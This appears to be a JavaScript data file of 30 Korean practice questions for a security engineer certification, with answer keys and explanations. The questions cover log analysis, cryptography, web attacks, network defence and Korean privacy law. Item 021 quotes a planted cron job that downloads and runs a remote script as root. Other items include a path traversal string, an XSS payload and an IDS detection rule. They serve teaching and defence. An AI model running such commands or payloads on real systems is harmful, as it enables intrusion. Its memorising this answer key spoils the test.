// 1~10일 차 (난이도 하). 직접 만든 문제예요. 칸 설명은 index.js에 있어요.
// 검증(정답을 가리고 풀기, 해설 확인)을 통과하면 status를 "확인 완료"로 바꿔요.
export default [
  {
    id: "security-engineer-001", certId: "security-engineer", day: 1, subject: "시스템보안", status: "확인 완료",
    question: "재택근무가 없는 회사의 Windows 서버 로그이다. 공격자가 들어온 방법으로 가장 알맞은 해석은?",
    code: "03:02~03:09  이벤트 4625(로그온 실패) 210건, 로그온 유형 10, 원본 203.0.113.44\n03:10        이벤트 4624(로그온 성공)   1건, 로그온 유형 10, 원본 203.0.113.44, 계정 svc_backup",
    choices: [
      "백업 서비스로 등록된 악성 프로그램이 실행되었다",
      "파일 공유(SMB)에 비밀번호를 대입해 들어왔다",
      "서버 앞 키보드로 비밀번호를 대입해 들어왔다",
      "원격 데스크톱에 비밀번호를 대입해 들어왔다"
    ],
    answer: 4,
    explain: "로그온 유형 10은 원격 데스크톱이에요. 서비스 실행은 유형 5, 직접 로그온은 2, 파일 공유 접속은 3으로 남으므로 계정 이름이 아니라 유형 번호로 들어온 길을 구별해요."
  },
  {
    id: "security-engineer-002", certId: "security-engineer", day: 1, subject: "정보보안일반", status: "확인 완료",
    question: "민수가 지영에게 계약서를 보낸다. 지영만 읽을 수 있고, 민수가 보냈다는 것도 확인할 수 있어야 한다. 민수가 쓸 키를 바르게 짝지은 것은?",
    code: null,
    choices: [
      "서명은 민수의 공개키, 암호화는 지영의 개인키",
      "서명은 민수의 개인키, 암호화는 지영의 공개키",
      "서명과 암호화 모두 민수의 개인키",
      "서명은 지영의 공개키, 암호화는 민수의 개인키"
    ],
    answer: 2,
    explain: "서명은 민수만 할 수 있어야 하므로 민수의 개인키를 쓰고, 지영만 풀 수 있게 지영의 공개키로 암호화해요. 민수의 개인키로 처리한 것은 누구나 민수의 공개키로 볼 수 있어 비밀이 지켜지지 않아요."
  },
  {
    id: "security-engineer-003", certId: "security-engineer", day: 1, subject: "어플리케이션보안", status: "확인 완료",
    question: "회원이 로그인한 채 다른 사이트의 글을 열자, 숨겨진 양식이 우리 사이트에 '이메일 변경'을 요청해 처리되었다. 가장 알맞은 대책은?",
    code: null,
    choices: [
      "양식에 넣은 임의의 토큰을 확인한다",
      "세션 쿠키에 HttpOnly 속성만 넣는다",
      "모든 통신을 HTTPS로 암호화한다",
      "이메일 변경 요청을 GET 방식으로 바꾼다"
    ],
    answer: 1,
    explain: "브라우저가 쿠키를 자동으로 보내는 점을 노린 CSRF예요. 양식마다 넣은 예측할 수 없는 토큰은 다른 사이트가 알 수 없어 서버에서 걸러 낼 수 있고, HttpOnly와 HTTPS를 써도 쿠키는 요청에 그대로 붙어 가므로 막지 못해요."
  },
  {
    id: "security-engineer-004", certId: "security-engineer", day: 2, subject: "네트워크보안", status: "확인 완료",
    question: "DMZ(외부에 공개하는 구역)를 둔 회사의 방화벽 규칙이다. 웹 서버가 뚫렸을 때 피해가 내부로 번지는 것을 줄이기 위해 가장 먼저 고칠 규칙은?",
    code: "번호 | 출발지 | 목적지 | 포트 | 동작\n1 | 인터넷 | 웹 서버(DMZ) | 443 | 허용\n2 | 관리자 PC | 웹 서버(DMZ) | 22 | 허용\n3 | DMZ 전체 | 내부망 전체 | 모두 | 허용\n4 | 모두 | 모두 | 모두 | 차단",
    choices: [
      "1번의 443 포트를 다른 번호로 바꾼다",
      "2번을 지우고 인터넷 어디서나 22번을 열어 준다",
      "3번을 DB 서버의 필요한 포트만 열게 좁힌다",
      "4번을 맨 위로 올려 가장 먼저 비교하게 한다"
    ],
    answer: 3,
    explain: "3번 때문에 웹 서버를 차지한 공격자가 내부망 어디로든 갈 수 있어 DMZ를 나눈 뜻이 없어져요. 모두 차단하는 규칙을 맨 위로 올리면 정상 접속까지 모두 막혀요."
  },
  {
    id: "security-engineer-005", certId: "security-engineer", day: 2, subject: "정보보안관리 및 법규", status: "확인 완료",
    question: "쇼핑몰의 개인정보 처리 중, 처리 업무의 위탁이 아니라 '제3자 제공'에 해당해 원칙적으로 회원의 동의 등 별도의 근거가 필요한 것은?",
    code: null,
    choices: [
      "클라우드 업체에 회원 데이터베이스의 운영과 백업을 맡긴다",
      "제휴 보험사가 보험 상품 안내 전화를 걸도록 연락처를 넘긴다",
      "택배사가 결제된 상품을 배송하도록 받는 사람의 주소를 넘긴다",
      "외부 고객센터가 반품 문의에 답하도록 주문 내역을 조회하게 한다"
    ],
    answer: 2,
    explain: "보험 판매처럼 받는 쪽이 자기 목적을 위해 쓰면 제3자 제공이고, 배송이나 상담처럼 쇼핑몰의 일을 대신해 주는 것이면 위탁이에요. 위탁은 동의 대신 문서로 계약하고 맡긴 업무와 업체를 공개하며 관리·감독해야 해요."
  },
  {
    id: "security-engineer-006", certId: "security-engineer", day: 2, subject: "시스템보안", status: "확인 완료",
    question: "리눅스에서 getfacl로 본 파일의 접근 권한이다. 사용자 kim이 실제로 할 수 있는 것은?",
    code: "user::rw-\nuser:kim:rwx\ngroup::r--\nmask::r--\nother::---",
    choices: [
      "읽기와 쓰기",
      "읽기, 쓰기, 실행",
      "아무것도 못 함",
      "읽기만"
    ],
    answer: 4,
    explain: "mask는 따로 지정한 사용자와 그룹이 가질 수 있는 최대 권한이에요. kim에게 rwx를 적었어도 mask의 r--와 겹치는 읽기만 되므로, 권한을 점검할 때 mask까지 봐야 해요."
  },
  {
    id: "security-engineer-007", certId: "security-engineer", day: 3, subject: "정보보안일반", status: "확인 완료",
    question: "RSA에서 p = 5, q = 11, 공개 지수 e = 3이다. 개인 지수 d는? (1보다 크고 φ(n)보다 작은 값)",
    code: null,
    choices: [
      "13",
      "18",
      "27",
      "37"
    ],
    answer: 3,
    explain: "φ(n) = (5 - 1) × (11 - 1) = 40이고, 3 × d를 40으로 나눈 나머지가 1이 되는 수는 27(3 × 27 = 81)이에요. n = 55로 나누어 계산하면 37이라는 틀린 값이 나와요."
  },
  {
    id: "security-engineer-008", certId: "security-engineer", day: 3, subject: "어플리케이션보안", status: "확인 완료",
    question: "사용자가 고른 파일을 보내 주는 코드이다. name에 ../../etc/passwd를 넣으면 다른 폴더의 파일이 열린다. 가장 알맞은 수정은?",
    code: "base = \"/srv/files\"\npath = os.path.join(base, name)\nsend(open(path, \"rb\"))",
    choices: [
      "파일을 열지 못하면 자세한 경로를 화면에 보여 준다",
      "name의 길이를 30자로 제한한다",
      "name에서 '../'를 찾아 한 번만 지운다",
      "실제 경로가 base 폴더 안일 때만 연다"
    ],
    answer: 4,
    explain: "realpath로 ../와 링크를 모두 푼 실제 위치를 구해 허용한 폴더 안인지 봐야 해요. 한 번만 지우면 '....//'처럼 지운 뒤에 다시 '../'가 되는 글자로 피해 갈 수 있어요."
  },
  {
    id: "security-engineer-009", certId: "security-engineer", day: 3, subject: "네트워크보안", status: "확인 완료",
    question: "사내 무선랜은 모두 같은 비밀번호를 쓴다. 퇴사자가 생겨도 그 사람만 바로 막고, 누가 접속했는지도 남기려면 어떤 방식으로 바꿔야 하는가?",
    code: null,
    choices: [
      "WPA3-Personal로 바꾸고 비밀번호를 길게 한다",
      "WPA3-Enterprise(802.1X)로 바꾼다",
      "무선랜 이름(SSID)을 숨긴다",
      "허용할 MAC 주소만 등록해 둔다"
    ],
    answer: 2,
    explain: "802.1X는 직원마다 다른 계정이나 인증서로 인증 서버(RADIUS)에서 확인해서 한 사람만 끊을 수 있어요. MAC 주소는 바꿀 수 있고 사람이 아니라 장치를 가리키므로 누가 썼는지 확인하기 어려워요."
  },
  {
    id: "security-engineer-010", certId: "security-engineer", day: 4, subject: "정보보안관리 및 법규", status: "확인 완료",
    question: "온라인 동호회가 회원 관리를 위해 주민등록번호를 받으려고 한다. 이를 요구하거나 허용하는 법령은 없고 급박한 사정도 아니다. 개인정보 보호법에 따른 판단은?",
    code: null,
    choices: [
      "회원에게 따로 동의를 받으면 받을 수 있다",
      "암호화해서 저장하면 받을 수 있다",
      "회원이 동의해도 받을 수 없다",
      "뒷자리만 받으면 제한 없이 받을 수 있다"
    ],
    answer: 3,
    explain: "주민등록번호는 법령에 구체적인 근거가 있거나 급박한 이익이 명백할 때 등에만 처리할 수 있고, 동의는 근거가 되지 않아요. 암호화는 처리할 수 있는 경우에 추가로 지켜야 하는 의무예요."
  },
  {
    id: "security-engineer-011", certId: "security-engineer", day: 4, subject: "시스템보안", status: "확인 완료",
    question: "아래처럼 운영하던 컨테이너에서 --privileged만 빼고 다시 실행했다. 공격자가 이 컨테이너의 root 권한을 얻으면 서버의 파일은 어떻게 되는가? (Docker 기본 설정이고, SELinux 같은 다른 통제는 없다)",
    code: "# Dockerfile에 USER 지정 없음 (root로 실행)\ndocker run --privileged -v /:/host web-app",
    choices: [
      "서버의 파일을 /host를 통해 읽고 고칠 수 있다",
      "/host는 복사본이라 서버의 원본은 바뀌지 않는다",
      "/host가 읽기 전용으로 바뀌어 읽을 수만 있다",
      "서버에서는 일반 사용자로 취급되어 공개된 파일만 읽는다"
    ],
    answer: 1,
    explain: "-v로 연결한 폴더는 서버의 원본이고 따로 적지 않으면 쓰기도 돼요. 기본 설정에서는 컨테이너의 root가 서버에서도 root(UID 0)라서, --privileged를 빼는 것과 함께 / 연결을 없애고 일반 사용자로 실행해야 해요."
  },
  {
    id: "security-engineer-012", certId: "security-engineer", day: 4, subject: "정보보안일반", status: "확인 완료",
    question: "보안 등급은 1급이 가장 높고 2급, 3급 순서이다. 기밀이 새는 것을 막는 벨-라파둘라 모델에서 2급 사용자에게 허용되는 것은?",
    code: null,
    choices: [
      "1급 문서 읽기와 1급 문서에 쓰기",
      "3급 문서 읽기와 3급 문서에 쓰기",
      "1급 문서 읽기와 3급 문서에 쓰기",
      "3급 문서 읽기와 1급 문서에 쓰기"
    ],
    answer: 4,
    explain: "위 등급은 읽지 못하고(정보를 알게 됨) 아래 등급에는 쓰지 못해요(정보가 아래로 샘). 3급 문서에 쓰면 2급 내용이 3급 사용자에게 보일 수 있어요. 무결성을 지키는 비바 모델은 방향이 반대예요."
  },
  {
    id: "security-engineer-013", certId: "security-engineer", day: 5, subject: "어플리케이션보안", status: "확인 완료",
    question: "서버가 아래 응답 헤더를 보낸다. 공격자가 댓글에 <script>steal()</script>를 넣는 데 성공했을 때 브라우저의 동작은?",
    code: "Content-Security-Policy: script-src 'self'",
    choices: [
      "실행하지만 쿠키는 지운 뒤에 실행한다",
      "사용자에게 물어보고 허락하면 실행한다",
      "페이지에 직접 쓰인 스크립트라서 실행하지 않는다",
      "같은 사이트의 페이지에 있으므로 실행한다"
    ],
    answer: 3,
    explain: "script-src 'self'는 같은 사이트에서 불러온 스크립트 파일만 허용하고 페이지 안에 직접 쓴 스크립트는 막아요. 'unsafe-inline'을 더하면 이 보호가 사라지며, 출력 인코딩과 함께 쓰는 추가 방어선이에요."
  },
  {
    id: "security-engineer-014", certId: "security-engineer", day: 5, subject: "네트워크보안", status: "확인 완료",
    question: "우리 서버는 DNS 질문을 보낸 적이 없는데 아래 통신이 몰려온다. 공격 방식과 알맞은 대응은?",
    code: "프로토콜: UDP, 출발지 포트: 53\n출발지: 공개된 DNS 서버 4,000여 곳\n패킷 크기: 대부분 3,000바이트가 넘어 조각나 있음",
    choices: [
      "SYN 플러딩, 우리 서버에서 SYN 쿠키를 켠다",
      "DNS 반사·증폭 공격, 통신사나 방어 서비스에서 미리 거른다",
      "DNS 캐시 포이즈닝, 우리 PC들의 DNS 기록을 지운다",
      "DNS 터널링, 내부 PC가 보내는 질문의 길이를 제한한다"
    ],
    answer: 2,
    explain: "공격자가 우리 주소인 척 짧은 질문을 보내 큰 응답이 우리에게 몰리게 한 거예요. 회선이 먼저 꽉 차므로 서버 앞단이 아니라 더 위쪽에서 걸러야 하고, UDP라서 SYN 쿠키는 소용없어요."
  },
  {
    id: "security-engineer-015", certId: "security-engineer", day: 5, subject: "정보보안관리 및 법규", status: "확인 완료",
    question: "직원이 메일을 잘못 보내 고객 300명의 이름과 이메일이 외부에 유출되었다. 해킹은 아니고 민감정보와 고유식별정보도 없으며, 바로 통지하기 어려운 사정도 없다. 개인정보 보호법령에 따른 조치로 옳은 것은?",
    code: null,
    choices: [
      "고객에게 72시간 안에 알리되, 신고 의무 대상은 아니다",
      "개인정보보호위원회에만 신고하고 고객에게는 알리지 않는다",
      "원인 조사를 모두 마친 뒤에 고객에게 알리면 된다",
      "1,000명보다 적으므로 고객에게 알리지 않아도 된다"
    ],
    answer: 1,
    explain: "통지는 유출된 사람이 한 명이라도 해야 해요. 위원회나 KISA 신고는 1,000명 이상이거나, 민감·고유식별정보이거나, 외부의 불법 접근으로 유출된 경우에 해요. 조사가 끝나지 않았으면 확인된 내용부터 먼저 알려야 해요."
  },
  {
    id: "security-engineer-016", certId: "security-engineer", day: 6, subject: "시스템보안", status: "확인 완료",
    question: "시험 입력으로 긴 글자를 넣자 프로그램이 아래 메시지를 남기고 스스로 멈췄다. 이 메시지를 낸 보호 기법은?",
    code: "*** stack smashing detected ***: terminated",
    choices: [
      "데이터 실행 방지(DEP/NX)",
      "주소 검사기(AddressSanitizer)",
      "주소 공간 배치 난수화(ASLR)",
      "스택 카나리"
    ],
    answer: 4,
    explain: "반환 주소 앞에 넣어 둔 확인용 값(카나리)이 바뀐 것을 함수가 끝날 때 알아챈 거예요. ASLR은 주소를 짐작하기 어렵게 하고 DEP는 데이터 영역의 코드 실행을 막을 뿐, 덮어쓴 것을 검사하지는 않아요."
  },
  {
    id: "security-engineer-017", certId: "security-engineer", day: 6, subject: "정보보안일반", status: "확인 완료",
    question: "서버의 개인키가 유출되었는데 인증서의 유효 기간은 아직 8개월 남았다. 가장 알맞은 조치는?",
    code: null,
    choices: [
      "인증서를 폐기 신청하고 새 키로 다시 발급받는다",
      "인증서는 두고 서버의 IP 주소를 바꾼다",
      "같은 키로 인증서의 유효 기간만 늘려 다시 발급받는다",
      "유효 기간이 끝날 때까지 접속 기록만 살펴본다"
    ],
    answer: 1,
    explain: "기간이 남은 인증서는 CRL(폐기 목록)이나 OCSP(실시간 상태 확인)로 못 쓰게 되었다고 알려야 해요. 같은 키로 다시 발급받으면 그 키를 가진 공격자가 계속 우리 서버인 척할 수 있어요."
  },
  {
    id: "security-engineer-018", certId: "security-engineer", day: 6, subject: "어플리케이션보안", status: "확인 완료",
    question: "도메인에 DNSSEC를 적용했는데도 카페 와이파이에서 누가 어떤 사이트 이름을 물어보는지 보인다. 이유와 보완책으로 옳은 것은?",
    code: null,
    choices: [
      "응답이 위조된 것이므로, 기록을 다시 서명한다",
      "응답의 위조만 막으므로, DoH나 DoT도 쓴다",
      "캐시가 남아 있기 때문이므로, TTL을 0으로 바꾼다",
      "서명 키가 짧기 때문이므로, 더 긴 키로 다시 서명한다"
    ],
    answer: 2,
    explain: "DNSSEC는 응답에 서명해 위조를 막을 뿐 내용을 숨기지 않아요. DoH와 DoT는 PC와 DNS 서버 사이를 암호화하지만 답이 원래 것인지는 확인하지 않으므로, 둘은 서로 보완해요."
  },
  {
    id: "security-engineer-019", certId: "security-engineer", day: 7, subject: "네트워크보안", status: "확인 완료",
    question: "침입 탐지 시스템의 규칙이다. 패킷 내용을 풀거나 바꾸지 않고 그대로 비교한다면, 경보가 울리는 요청은?",
    code: "alert tcp any any -> 192.168.1.10 80 (msg:\"path traversal\";\n  flow:to_server,established; content:\"../\"; sid:1000001;)",
    choices: [
      "192.168.1.10의 80번으로 보낸 GET /view?f=%2e%2e%2fa.txt",
      "192.168.1.10의 443번으로 보낸 GET /view?f=../../a.txt",
      "192.168.1.10의 80번으로 보낸 GET /view?f=../../a.txt",
      "192.168.1.10이 80번에서 내보낸 응답 속의 ../../a.txt"
    ],
    answer: 3,
    explain: "규칙은 80번 포트로 서버에 들어가는 내용에서 '../'를 찾아요. %2e%2e%2f는 뜻은 같아도 글자가 달라 놓치므로 주소를 풀어서 비교하는 기능이 필요하고, 443번의 TLS 통신은 포트도 다르고 내용도 암호화되어 있어요."
  },
  {
    id: "security-engineer-020", certId: "security-engineer", day: 7, subject: "정보보안관리 및 법규", status: "확인 완료",
    question: "침해된 서버가 아직 켜져 있고 분석이 필요하다. 증거를 모으는 순서로 가장 알맞은 것은?",
    code: null,
    choices: [
      "전원 끄기 → 메모리와 연결 상태 → 디스크 → 백업 자료",
      "백업 자료 → 디스크 → 임시 파일 → 메모리와 연결 상태",
      "디스크 → 메모리와 연결 상태 → 백업 자료 → 임시 파일",
      "메모리와 연결 상태 → 임시 파일 → 디스크 → 백업 자료"
    ],
    answer: 4,
    explain: "먼저 사라지는 것(휘발성이 큰 것)부터 모아야 해요. 전원을 끄면 메모리에만 있던 악성 프로그램과 접속 정보가 없어지므로, 끄기 전에 기록하고 디스크는 그 뒤에 복제해요."
  },
  {
    id: "security-engineer-021", certId: "security-engineer", day: 7, subject: "시스템보안", status: "확인 완료",
    question: "점검 중 만든 사람을 알 수 없는 /etc/cron.d/sysupdate 파일을 찾았다. 해석과 조치로 가장 알맞은 것은?",
    code: "*/5 * * * * root curl -s http://198.51.100.9/a | sh",
    choices: [
      "5분마다 외부 명령을 root로 받아 실행하므로, 격리하고 증거를 남긴 뒤 없앤다",
      "root가 만든 예약 작업이므로, 정상으로 보고 목록에 등록한다",
      "매일 5시에 시스템을 업데이트하므로, 그대로 두고 결과만 확인한다",
      "5분마다 파일을 외부로 보내므로, 이 파일만 지우면 조치가 끝난다"
    ],
    answer: 1,
    explain: "*/5는 5분마다라는 뜻이고, 받은 내용을 sh로 바로 실행해 공격자가 계속 명령을 내릴 수 있는 통로예요. 파일만 지우면 다른 곳에 남은 악성 파일이나 처음 들어온 길을 놓칠 수 있어요."
  },
  {
    id: "security-engineer-022", certId: "security-engineer", day: 8, subject: "정보보안일반", status: "확인 완료",
    question: "스트림 방식(CTR 모드)에서 같은 키와 같은 논스로 두 메시지를 암호화했다. 같은 위치의 값이 아래와 같을 때, 키를 몰라도 알아낼 수 있는 평문2의 값은?",
    code: "평문1  = 0x41\n암호문1 = 0x73\n암호문2 = 0x60",
    choices: [
      "0x21",
      "0x13",
      "0x52",
      "0x32"
    ],
    answer: 3,
    explain: "평문1과 암호문1을 XOR하면 섞은 값 0x32가 나오고, 이를 암호문2와 XOR하면 0x52예요. 논스가 같으면 섞는 값도 같아져 한쪽 내용만 알아도 다른 쪽이 드러나므로, 같은 키에서 논스를 다시 쓰면 안 돼요."
  },
  {
    id: "security-engineer-023", certId: "security-engineer", day: 8, subject: "어플리케이션보안", status: "확인 완료",
    question: "아래 메일을 받았다. example.com의 DMARC 정책은 p=quarantine일 때 결과는?",
    code: "화면에 보이는 보낸 사람(From): ceo@example.com\nSPF: pass (검사한 도메인: mailer.test)\nDKIM: 서명 없음",
    choices: [
      "SPF가 통과했으므로 DMARC도 통과해 받은 편지함으로 간다",
      "SPF 도메인이 From과 달라 실패하고 격리 대상이 된다",
      "DMARC는 From을 보지 않으므로 판단하지 않는다",
      "DKIM이 없으면 정책과 관계없이 늘 거부된다"
    ],
    answer: 2,
    explain: "DMARC는 SPF나 DKIM을 통과한 도메인이 화면에 보이는 From의 도메인과 맞는지(정렬)까지 봐요. SPF는 봉투의 발신 도메인만 확인하므로, 공격자가 자기 도메인으로 통과하고 From만 속이는 것을 막지 못해요."
  },
  {
    id: "security-engineer-024", certId: "security-engineer", day: 8, subject: "네트워크보안", status: "확인 완료",
    question: "하루 10만 건의 통신 중 공격은 100건이다. 탐지 장비가 공격의 90%를 잡고 정상 통신의 1%를 공격으로 잘못 본다면, 경보가 울렸을 때 진짜 공격일 확률은 약 얼마인가?",
    code: null,
    choices: [
      "8%",
      "50%",
      "90%",
      "99%"
    ],
    answer: 1,
    explain: "진짜 경보는 90건이지만 정상 99,900건의 1%인 999건도 울려서 90 ÷ 1,089는 약 8%예요. 공격이 드물면 오탐 비율이 낮아 보여도 경보의 대부분이 오탐이므로, 다른 로그와 함께 봐서 걸러야 해요."
  },
  {
    id: "security-engineer-025", certId: "security-engineer", day: 9, subject: "정보보안관리 및 법규", status: "확인 완료",
    question: "아래 조건에서 보안 대책의 연간 순이익(줄어든 예상 손실 - 대책 비용)은?",
    code: "자산 가치: 1억 원\n사고 한 번에 잃는 비율: 30%\n연간 발생 횟수: 대책 전 0.5번, 대책 후 0.1번\n대책 비용: 연 800만 원",
    choices: [
      "700만 원",
      "1,200만 원",
      "400만 원",
      "2,200만 원"
    ],
    answer: 3,
    explain: "한 번의 손실은 3,000만 원이라 연간 예상 손실은 1,500만 원에서 300만 원으로 줄어요. 줄어든 1,200만 원에서 비용 800만 원을 빼면 400만 원이라 비용보다 효과가 커요."
  },
  {
    id: "security-engineer-026", certId: "security-engineer", day: 9, subject: "시스템보안", status: "확인 완료",
    question: "AWS 서버(EC2)의 웹 프로그램에 '서버가 대신 주소를 열어 주는' 약점(SSRF)이 있다. 공격자가 이를 이용해 메타데이터 서비스(IMDS, 169.254.169.254)에서 임시 자격 증명을 읽는 것을 어렵게 하는 설정은?",
    code: null,
    choices: [
      "IMDSv1과 IMDSv2를 모두 허용하고 웹 서버에 HTTPS를 적용한다",
      "IMDSv2만 허용하고 서버에 붙은 역할의 권한을 줄인다",
      "보안 그룹의 인바운드 규칙에서 169.254.169.254를 뺀다",
      "서버의 공인 IP 주소를 없애고 앞에 로드 밸런서를 둔다"
    ],
    answer: 2,
    explain: "IMDSv2는 먼저 PUT 요청으로 토큰을 받아야 해서 단순히 주소만 여는 SSRF로는 자격 증명을 읽기 어렵고, 역할의 권한을 줄이면 뚫려도 피해가 작아요. SSRF 요청은 서버 안에서 나가므로 인바운드 규칙이나 공인 IP를 바꿔도 막지 못해요."
  },
  {
    id: "security-engineer-027", certId: "security-engineer", day: 9, subject: "정보보안일반", status: "확인 완료",
    question: "20년 동안 비밀로 해야 하는 자료를 인터넷으로 보낸다. 지금은 ECDH로 키를 교환하고, AES-256으로 암호화하고, ECDSA로 서명한다. '지금 모아 두었다가 양자 컴퓨터가 나오면 푸는' 위협에 대비해 가장 먼저 바꿔야 할 것은?",
    code: null,
    choices: [
      "서명을 ECDSA에서 ML-DSA로 바꾼다",
      "ECDH의 곡선을 P-256에서 P-521로 바꾼다",
      "암호화를 AES-256에서 ChaCha20으로 바꾼다",
      "키 교환을 ECDH에서 ML-KEM으로 바꾼다"
    ],
    answer: 4,
    explain: "큰 양자 컴퓨터는 곡선이 커도 ECDH를 풀 수 있어서, 모아 둔 통신의 키가 나중에 드러나요. ML-KEM은 이에 대비한 표준 방식이고 AES-256은 충분히 안전한 것으로 봐요. 서명도 바꿔야 하지만, 나중에 서명을 위조해도 이미 모아 둔 자료가 풀리지는 않아 키 교환이 먼저예요."
  },
  {
    id: "security-engineer-028", certId: "security-engineer", day: 10, subject: "어플리케이션보안", status: "확인 완료",
    question: "데이터베이스 파일 전체를 저장할 때 암호화(TDE)했는데, 웹의 SQL 삽입 공격으로 카드 번호가 그대로 유출되었다. 이유와 보완책으로 옳은 것은?",
    code: null,
    choices: [
      "조회할 때 저절로 풀리므로, 매개변수화와 열 암호화를 더한다",
      "디스크를 훔쳐 간 것이므로, 서버실의 출입 통제를 강화한다",
      "암호화 키가 짧아 풀렸으므로, TDE의 키 길이를 두 배로 늘린다",
      "백업이 암호화되지 않았으므로, 백업 파일에도 TDE를 적용한다"
    ],
    answer: 1,
    explain: "TDE는 디스크나 백업 파일을 훔쳐 갔을 때를 막는 대책이라, 데이터베이스가 정상으로 처리하는 SQL에는 풀린 값을 줘요. SQL의 값을 매개변수로 나눠 삽입을 막고, 카드 번호 열은 다른 키로 따로 암호화하면 피해를 더 줄일 수 있어요."
  },
  {
    id: "security-engineer-029", certId: "security-engineer", day: 10, subject: "네트워크보안", status: "확인 완료",
    question: "협력사 직원이 사내 업무 시스템을 원격으로 쓰게 하려고 한다. 제로 트러스트 원칙에 가장 맞는 설계는? (접속 위치는 회사나 협력사의 IP 주소에서 왔는지를 뜻한다)",
    code: null,
    choices: [
      "VPN에 연결할 때 사용자와 접속 위치를 확인하고, 협력사용 서버 구역을 연다",
      "앱에 연결할 때 사용자와 기기 상태를 확인하고, 요청한 앱을 연다",
      "VPN에 연결할 때 사용자와 기기 상태를 확인하고, 협력사용 서버 구역을 연다",
      "앱에 연결할 때 사용자와 접속 위치를 확인하고, 요청한 앱을 연다"
    ],
    answer: 2,
    explain: "제로 트러스트는 네트워크 위치만으로 믿지 않고, 자원마다 사용자와 기기 상태를 확인한 뒤 필요한 만큼만 열어 줘요. 서버 구역을 통째로 열면 계정이 유출되었을 때 구역 안의 다른 서버로 옮겨 가기 쉬워요. 접속 위치는 참고할 수 있지만, 기기가 안전한지는 알려 주지 않아요."
  },
  {
    id: "security-engineer-030", certId: "security-engineer", day: 10, subject: "정보보안관리 및 법규", status: "확인 완료",
    question: "정보통신서비스 제공자인 A사의 서버가 해킹되었다. 조사 결과 개인정보 유출은 없었고, 다른 법률에 따라 한 신고도 없다. 정보통신망법에 따른 의무로 옳은 것은?",
    code: null,
    choices: [
      "사고를 안 때부터 24시간 안에 과기정통부나 KISA에 신고한다",
      "개인정보 유출이 없으므로 신고하지 않아도 된다",
      "복구를 마치고 원인을 밝힌 뒤에 신고한다",
      "사고를 안 때부터 72시간 안에 개인정보보호위원회에 신고한다"
    ],
    answer: 1,
    explain: "침해사고 신고는 개인정보가 유출되지 않아도 해야 하고, 일시와 대응 현황부터 먼저 알린 뒤 더 확인된 내용을 추가로 신고해요. 72시간은 개인정보가 유출되었을 때 적용하는 다른 법의 기준이에요."
  }
];
